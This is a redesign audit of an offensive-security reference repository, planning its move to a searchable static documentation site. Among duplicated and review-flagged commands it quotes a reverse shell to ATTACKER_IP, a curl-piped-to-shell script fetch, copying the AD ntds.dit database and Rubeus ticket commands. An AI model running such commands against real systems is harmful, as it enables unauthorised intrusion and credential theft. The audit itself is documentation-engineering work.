# Redesign Audit — `offsec-reference`

- **Audited commit:** `42dec82` (`main`, "Expand coverage across all sections")
- **Branch for this work:** `redesign/offsec-reference`
- **Method:** every tracked file was read in full; structure was measured by
  parsing each file with a CommonMark parser (markdown-it-py 4.3.0) rather than
  by eye. Line numbers below refer to the audited commit.

---

## 1. Existing architecture

### What the repository actually contains

| Path | Lines | Bytes | Role |
|---|---:|---:|---|
| `README.md` | 51 | 2,419 | Overview, scope notice, layout, usage, conventions, tool links |
| `information-gathering/information-gathering.md` | 329 | 11,022 | OSINT, DNS, scanning, per-service + web enumeration |
| `privilege-escalation/linux-privesc.md` | 310 | 10,836 | Linux local privilege escalation |
| `privilege-escalation/windows-privesc.md` | 252 | 9,070 | Windows local privilege escalation |
| `privilege-escalation/active-directory-privesc.md` | 277 | 10,771 | Active Directory attack paths |
| `tunneling/tunneling-pivoting.md` | 199 | 6,992 | SSH, chisel, ligolo-ng, socat, proxychains, Windows-native, DNS/ICMP |
| `post-exploitation/post-exploitation.md` | 260 | 10,712 | Shells, transfer, looting, lateral movement, persistence, cleanup |

Seven Markdown files, two commits, nothing else.

### Requested inventory, item by item

| Item | Finding |
|---|---|
| Frameworks / technologies | **None.** Plain Markdown, rendered only by GitHub's Markdown renderer. |
| Existing website pages | **None.** No HTML anywhere in the repository. |
| CSS / design system | **None.** |
| JavaScript functionality | **None.** |
| Navigation | GitHub's file browser plus one hand-written layout tree in `README.md`. Pages have no table of contents, no prev/next, no breadcrumbs. |
| Search | **None** beyond GitHub's repository search (not available offline, not scoped to headings). |
| Build / deployment config | **None.** No build script, CI workflow, `.gitignore`, license, or package manifest. |
| Tests | **None.** |
| Assets | None referenced, so none missing. |
| Internal links | **Zero clickable internal links.** Every cross-reference is plain text (see §4). |
| External links | 8 bare URLs in `README.md`, 1 in `post-exploitation.md`; they work on GitHub only because GitHub auto-links bare URLs. Reachability was not checked (no general outbound network in this environment). |

### Content structure (measured)

| File | H2 | H3 | Code blocks | Blocks without a language | Tables |
|---|---:|---:|---:|---:|---:|
| information-gathering.md | 9 | 21 | 26 | 0 | 0 |
| linux-privesc.md | 14 | 10 | 29 | 0 | 0 |
| windows-privesc.md | 12 | 10 | 22 | **18** | 1 |
| active-directory-privesc.md | 20 | 0 | 20 | 2 | 0 |
| tunneling-pivoting.md | 12 | 5 | 15 | 3 | 0 |
| post-exploitation.md | 11 | 11 | 20 | 6 | 0 |
| README.md | 4 | 0 | 1 | 1 | 0 |

**Features that must be preserved**

1. Every command, comment, note, and table row (no technical information may be lost).
2. Readability directly on GitHub: Markdown stays the source of truth.
3. The `UPPER_CASE` placeholder convention and the prompt conventions
   (`attacker$`, `victim$`, `PS>`, `C:\>`).
4. The scope/authorization statements on the README and at the top of each file.
5. The "enumerate first, then exploit" methodology that each file opens with.
6. Git history: no rewriting, no force-push.

---

## 2. Current strengths

- **Dense, practical coverage.** 1,627 lines across six topic files covering
  the full engagement lifecycle (recon → privesc → AD → pivoting →
  post-exploitation).
- **Consistent placeholders** (`TARGET_IP`, `DC_IP`, `NTHASH`, `ATTACKER_IP`) and
  prompt prefixes make commands substitutable and show where each one runs.
- **Methodology framing.** Each file opens with "enumerate first", and the
  recon file ends with "next step" routing to other files.
- **Scope notices** are present in the README and in most file intros.
- **Phase-based grouping** maps to how an engagement actually progresses.
- **Bash blocks are language-tagged** in the Linux, recon, and tunneling files.
- **Markdown source** — diffable, reviewable, portable.

---

## 3. Current weaknesses

### Information architecture

- **Monolithic pages.** Each topic is one 200–330-line file with no table of
  contents. Finding "Kerberoasting" means scrolling or using browser find.
- **Appended sections instead of integrated ones.** The "Expand coverage"
  commit added catch-all sections at the end of each file rather than extending
  the relevant section, so related material is split far apart:

  | File | Appended section | Belongs with |
  |---|---|---|
  | linux-privesc.md | §14 *Capabilities quick wins* (L283) | §5 Capabilities (L94) |
  | linux-privesc.md | §14 *LD_PRELOAD …* (L246) | §3 Sudo rights (L44) |
  | linux-privesc.md | §14 *pkexec / PwnKit* (L261) | §10 Kernel exploits (L162) |
  | linux-privesc.md | §14 *Container escapes (more)* (L292) | §11 Containers (L178) |
  | windows-privesc.md | §12 *privilege table*, *More Potato* (L194, L222) | §3 Token privileges (L35) |
  | windows-privesc.md | §12 *DLL hijacking (worked flow)* (L214) | §9 DLL hijacking (L159) |
  | windows-privesc.md | §12 *Unquoted service path (worked)* (L247) | §4b Unquoted path (L76) |
  | windows-privesc.md | §12 *Saved credentials & autologon* (L229) | §6 Credential hunting (L110) |
  | active-directory-privesc.md | §15 *Deeper enumeration* (L225) | §1–2 Enumeration (L18, L37) |
  | active-directory-privesc.md | §18 *ACL edges map* (L258) | §9 ACL abuse (L133) |
  | active-directory-privesc.md | §19 *PtT / S4U* (L269) | §7 PtH/PtT (L104), §10 Delegation (L160) |
  | post-exploitation.md | §11 *Persistence catalog* (L218) | §8 Persistence (L169) |
  | post-exploitation.md | §12 *Credential looting — expanded* (L240) | §5 Credential looting (L96) |
  | tunneling-pivoting.md | §11 *Double pivot*, *Windows native SSH* (L173, L188) | §3 ligolo-ng, §6 Windows-native |

- **Duplicated commands.** 5 command lines repeat inside a file (e.g.
  `getcap -r / 2>/dev/null` twice in linux-privesc.md; the unquoted-service
  `wmic … findstr` pipeline twice in windows-privesc.md), and 7 repeat across
  files (e.g. `bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1` in both the Linux and
  post-exploitation files). Consolidating them is an editorial decision; this
  redesign co-locates them but does **not** delete any.
- **"Privilege escalation" mixes three domains** (Linux, Windows, AD) in one
  folder although they share no techniques.

### Consistency

- **Section numbering:** information-gathering.md jumps from §8 to §10 (no §9);
  the AD and tunneling files start at §0, the others at §1.
- **Floating H3s:** *Recon → next step* (recon L286) and *Quick picker*
  (tunneling L163) sit after `---` rules with no parent H2.
- **Missing language identifiers:** 30 code blocks have none — 18 of 22 in
  windows-privesc.md — so they cannot be highlighted or labelled.
- **Mixed fence styles** in the Windows material: some `cmd`, most untagged.

### Presentation

- No syntax highlighting outside GitHub, no copy buttons, no heading anchors in
  the source, no dark/print styling of our own, no offline-friendly format.

---

## 4. Broken or incomplete features

### 4.1 Rendering bug (confirmed)

**`post-exploitation.md:214` — stray code fence.** A lone ```` ``` ```` after the
cleanup checklist opens a code block that runs until L229. Parsed with a
CommonMark renderer, the rendered H2 sequence is §8, §9, §10, **§12**: the
*§11 Persistence catalog* heading, its *Linux* sub-heading, and its
` ```bash ` fence line are displayed as literal code text. GitHub renders it the
same way. **Fix:** delete the stray fence line; no content changes.

### 4.2 Cross-references that do not link

None of these are clickable, and the `§N` numbers become meaningless once
content is reorganized:

| Location | Text |
|---|---|
| information-gathering.md:136 | `### DNS (53)  — see section 2.` |
| information-gathering.md:146 | `# full web enum -> section 6` (code comment) |
| information-gathering.md:272 | `# Match versions found in section 5 to CVEs…` (code comment) |
| information-gathering.md:287–290 | *Recon → next step* list (paths in code spans) |
| linux-privesc.md:216 | `… — see post-exploitation.md` (code comment) |
| post-exploitation.md:194 | `` …lives in `../privilege-escalation/active-directory-privesc.md`. `` |

### 4.3 Commands flagged for technical review

These were found while reading. They are **not** being silently "fixed": each
will be marked with a visible *Needs review* note next to the original command,
so a reviewer can verify against primary documentation.

| Location | Command (as written) | Concern |
|---|---|---|
| linux-privesc.md:13 | `curl … linpeas.sh \| sh -a …` | `-a` goes to `sh`, not to LinPEAS. Arguments to a piped script are normally passed as `sh -s -- -a`. |
| windows-privesc.md:12 | `PS> .\PowerUp.ps1; Invoke-AllChecks` | Running a script does not keep its functions in the session; it is normally dot-sourced (`. .\PowerUp.ps1`) or imported first. |
| windows-privesc.md:49 | `robocopy /b C:\Windows\NTDS . ntds.dit` | On a running DC the file is held open by AD; copies are usually taken from a volume shadow copy. |
| windows-privesc.md:136 | `PS> Get-WebCredential` | Not a built-in cmdlet; the source script/module is not named. |
| active-directory-privesc.md:167 | `Rubeus.exe asktgt /user:DC$ … /ptt` | `asktgt` needs the account's key; a TGT captured with `monitor` is normally injected with `ptt`. |
| post-exploitation.md:161 | `winrs -r:TARGET USER -p:PASS cmd` | The user name is given without the `-u:` switch. |
| information-gathering.md:308 | `getallurls (gau) DOMAIN` | Not a runnable command line; the binary is `gau`. |
| information-gathering.md:232 | `mongo --host TARGET_IP` | The legacy `mongo` shell was replaced by `mongosh` in current MongoDB releases. |
| tunneling-pivoting.md:185 | `gost -L socks5://:1080 -F forward` | `-F` takes a proxy-node URL; `forward` is not one, so the intent is unclear. |
| tunneling-pivoting.md:178 | `listener_add … --to 0.0.0.0:11601` | Unusual destination for a relay listener; confirm against ligolo-ng's documentation. |

### 4.4 Deliberately elided commands

Present as incomplete fragments; kept as-is and noted on the page:
`pth-net rpc password ...` (AD:141), `Rubeus.exe asktgt /user:DC$ ...` (AD:167),
`-domain-sid S-1-5-21-...` (AD:200), `powershell -c "Register-WmiEvent ..."`
(post-ex:237).

### 4.5 Unverified content (whole repository)

No command carries a citation to the tool's own documentation, and none has a
recorded verification status. Under this project's integrity rules every page is
therefore **unverified** until reviewed. The redesign makes that status visible
on every page rather than implying verification.

---

## 5. Proposed improvements

### 5.1 Information architecture

Organise by **domain**, ordered by **engagement phase**. Only categories that
existing content supports are created (no empty "Cloud" or "Forensics" sections).

| Category | Pages (original sections) |
|---|---|
| **Getting Started** (guide) | Getting started (README: how to use, conventions, tool sources), Contributing (new: editing and verification workflow) |
| **Information Gathering** | Overview (intro, next steps) · Passive OSINT (§1) · DNS Enumeration (§2) · Network Scanning (§3–4) · Service Enumeration (§5) · Web Application Enumeration (§6) · External Attack Surface (§10) · Vulnerability Analysis & Automation (§7–8) |
| **Linux Privilege Escalation** | Overview · Enumeration (§1–2) · Sudo (§3, §14 LD_PRELOAD, token reuse) · SUID, SGID & Capabilities (§4–5, §14) · Cron, Services & PATH (§6, §8, §14 systemd, PATH) · Weak Permissions & NFS (§7, §9) · Kernel & Polkit Exploits (§10, §14 PwnKit) · Containers (§11, §14) · Credentials & Session Hijacking (§12, §14) · Shell Stabilization (§13) |
| **Windows Privilege Escalation** | Overview · Enumeration (§1–2) · Token Privileges & Privileged Groups (§3, §12) · Service Misconfigurations (§4, §12) · Registry & Scheduled Tasks (§5, §8) · Credential Hunting (§6, §12) · UAC Bypass (§7) · DLL Hijacking (§9, §12) · Kernel & OS Exploits (§10) · Shells & Moving On (§11) |
| **Active Directory** | Overview (flow, toolboxes §0) · Enumeration (§1–2, §15) · Kerberos Roasting (§3–4) · Credential Access (§5–6, §8, §16) · Pass-the-Hash & Tickets (§7, §19) · ACL Abuse (§9, §18) · Delegation & Coercion (§10, §17) · AD CS Abuse (§11) · Domain Persistence (§12) · DC Vulnerabilities (§13) · Trusts & Forests (§14) |
| **Tunneling & Pivoting** | Overview (concepts, quick picker, internal web apps) · SSH & sshuttle (§1, §8) · chisel (§2) · ligolo-ng (§3, §11) · socat, proxychains & gost (§4–5, §11) · Windows-Native Pivoting (§6, §11) · Metasploit (§7) · Restricted Egress (§9, §11 rpivot) |
| **Post-Exploitation** | Overview · Shells (§1–2) · File Transfer (§3) · Situational Awareness (§4) · Credential Looting & Cracking (§5–6, §12) · Lateral Movement (§7) · Persistence (§8, §11) · Evidence & Cleanup (§9–10) |

57 pages in total. Every page records its origin (`origin:` front matter), and an
automated **content-preservation test** checks every original command line and
prose block against the new pages, using the audited commit as the baseline.

### 5.2 Platform

A static documentation site generated from the Markdown:

- **Generator:** a small Python build (`tools/`) using **markdown-it-py**
  (CommonMark parser), **Pygments** (build-time syntax highlighting, so no
  highlighting JavaScript is shipped) and **Jinja2** (layouts and reusable
  partials). Five pinned packages including transitive dependencies.
  Rejected alternatives: MkDocs-Material/Docusaurus (large dependency trees and
  a recognisable stock look); a hand-written Markdown parser (a maintenance
  liability).
- **Output:** plain HTML/CSS/JS with **relative URLs** and classic scripts, so
  the built site works on any static host *and* opened directly from disk —
  useful offline during an engagement.
- **Design system:** CSS custom-property tokens (colour, type, spacing, radius,
  motion) in one file; components in separate stylesheets.
- **Search:** build-time index of page titles, headings, and section text
  including commands; vanilla-JS search with keyboard support, grouping by
  category, match highlighting, and deep links to sections. No third-party
  search service.
- **Navigation:** expandable sidebar with active state, mobile drawer,
  breadcrumbs, per-page table of contents, related pages, prev/next.
- **Code blocks:** language label, copy button (rendered hidden and only enabled
  by JavaScript so it never appears non-functional), horizontal scrolling inside
  the block rather than the page.
- **Callouts:** GitHub alert syntax (`> [!NOTE]`, `> [!IMPORTANT]`,
  `> [!WARNING]`…) so callouts render on both GitHub and the site.
- **Status:** every migrated page shows *Unverified*, plus a count of
  *Needs review* notes.
- **Last updated:** taken from Git commit history when available; omitted, not
  guessed, when it is not.

### 5.3 Content fixes (minimal, all listed)

1. Remove the stray fence at post-exploitation.md:214.
2. Add language identifiers to the 28 untagged code blocks in the topic files
   (fence lines only). Of the 30 measured in §1, the other two are the stray
   fence (removed) and the README layout tree (replaced).
3. Replace the text-only cross-references in §4.2 with real links/page names.
4. Drop the `N.` prefixes from headings (numbers only made sense within the old
   single files).
5. Convert bare URLs to explicit Markdown links (GitHub auto-links bare URLs;
   CommonMark does not).
6. Add *Needs review* notes for the items in §4.3. No command is altered.

### 5.4 Quality gates

- Python `unittest`: build succeeds; every page renders; internal links and
  `#anchor` targets resolve; content preservation; search-index coverage;
  HTML structure (one `h1`, no skipped heading levels, unique ids, landmarks,
  labelled controls); WCAG contrast of the colour tokens.
- Playwright (Node, already installed here): viewports 360 / 390 / 768 / 1024 /
  1440 / 1920; no horizontal overflow; no console errors or failed requests;
  search, copy, mobile drawer, and keyboard behaviour.

### 5.5 Deviation from the requested phase order

Content migration (Phase 6) is done **before** the generator and templates
(Phases 2–5). That way every commit builds against real content instead of
placeholder text, and the front-matter schema is settled before templates use it.

---

## 6. Files that will need modification

| File | Action | Reason |
|---|---|---|
| `README.md` | **Modified** | Keep intro and scope notice; replace the obsolete layout tree; add build, test, and structure documentation. "How to use", "Conventions", and tool sources move to *Getting Started*. |
| `information-gathering/information-gathering.md` | **Removed after migration** | Split into `content/information-gathering/*.md`. Content preserved (test-enforced); history remains in Git. |
| `privilege-escalation/linux-privesc.md` | **Removed after migration** | → `content/linux-privilege-escalation/` |
| `privilege-escalation/windows-privesc.md` | **Removed after migration** | → `content/windows-privilege-escalation/` |
| `privilege-escalation/active-directory-privesc.md` | **Removed after migration** | → `content/active-directory/` |
| `tunneling/tunneling-pivoting.md` | **Removed after migration** | → `content/tunneling-and-pivoting/` |
| `post-exploitation/post-exploitation.md` | **Removed after migration** | → `content/post-exploitation/` |
| `content/**` | New | Migrated documentation and site configuration |
| `theme/**` | New | Jinja2 layouts/partials, CSS design system, JavaScript |
| `tools/**` | New | Build tool |
| `tests/**` | New | Unit, integration, and browser tests |
| `docs/DESIGN-SYSTEM.md` | New | Tokens and components reference |
| `requirements.txt`, `.gitignore`, `Makefile` | New | Reproducible build and test commands |

No file outside this repository is touched. Nothing is pushed.

---

## 7. Migration notes

Added with the content migration. The plan above is left as audited; these are
the points where the result differs from it or adds to it.

- **Page names.** The section-to-page mapping in §5.1 is unchanged. Names use
  sentence case and a few were tightened, for example "Kernel & Polkit Exploits"
  became *Kernel exploits* and "Shells & Moving On" became *Stabilize and move*.
- **Page count.** 56 Markdown pages so far: the 55 category and topic pages of
  §5.1 plus *Getting started*. *Contributing* is written together with the build
  documentation, which brings the total to the planned 57. `content/index.md`
  holds the homepage text and is not counted as a documentation page.
- **One more flagged command.** `net user svc 'P@ssw0rd!' /add && …`
  (post-exploitation §8): `cmd.exe` treats single quotes as ordinary characters,
  so the password would include them, and Windows PowerShell 5.1 rejects `&&`.
  It carries a *Needs review* note like the items in §4.3; the command itself is
  unchanged. That makes 11 *Needs review* notes.
- **Coverage gap made explicit.** The "Redis / Mongo / Memcached" heading lists
  no Memcached command; the page now says so in a note.
- **Warnings kept visible.** Heading qualifiers that were warnings ("last resort —
  can crash the box", "destructive — test carefully", "post-DA, lab/engagement
  scope", "scope-approved; always document for cleanup") became callouts where
  the heading became a page title.
- **Proof of preservation.** Every deliberate difference from the baseline is
  listed with a reason in `tests/content_preservation_exceptions.json`
  (41 prose and 17 code entries). The test fails on any other missing line or
  sentence, on a dropped duplicate, and on a stale exception.

---

## 8. Result

Added when the redesign was finished. The plan above is left as written; this
section records what was built and where it differs.

- **Pages.** 57 documentation pages as planned: the 55 category and topic
  pages, *Getting started* and *Contributing*, plus the home page.
  *Contributing* is in its own *About* group at the end of the sidebar instead
  of the *Getting Started* group of §5.1, so that "Next" on *Getting started*
  leads into the first category rather than into maintainer notes.
- **Legacy files.** The six files listed as "Removed after migration" in §6
  were removed in the content commit (`ea32d76`). Their text is in `content/`,
  enforced by the preservation test, and the originals remain in Git history.
- **Preservation exceptions.** 41 prose and 17 code entries, unchanged since
  §7, plus one `new_pages` entry for *Contributing*. Pages written new for the
  site are left out of the comparison, so their example lines can neither
  stand in for legacy text nor make an exception look stale.
- **Platform (§5.2).** Built as described. *Recently updated* on the home page
  needs commit dates from at least two different days; all content currently
  comes from commits made on the same day, so the section is hidden rather
  than showing an arbitrary order.
- **Quality gates (§5.4).** `make test` runs 45 Python tests. Landmarks and
  control labels are checked by the axe-core scan in the browser tests rather
  than by `unittest`. The browser tests add 320 px, the WCAG 1.4.10 reflow
  width, to the six planned widths.
- **Design system.** Documented in [`DESIGN-SYSTEM.md`](DESIGN-SYSTEM.md).

Not done, or not possible here:

- Browser tests run in Chromium only; Firefox and Safari were not tested.
- No screen-reader testing; automated checks cover only part of WCAG.
- Dark theme only (print has its own light stylesheet).
- Search matches substrings and word starts. It has no stemming and no typo
  tolerance.
- Every technical page is still *Unverified*, with 11 *Needs review* notes.
  Re-testing commands needs a lab and is outside this redesign.
- No hosting is configured and nothing has been pushed.
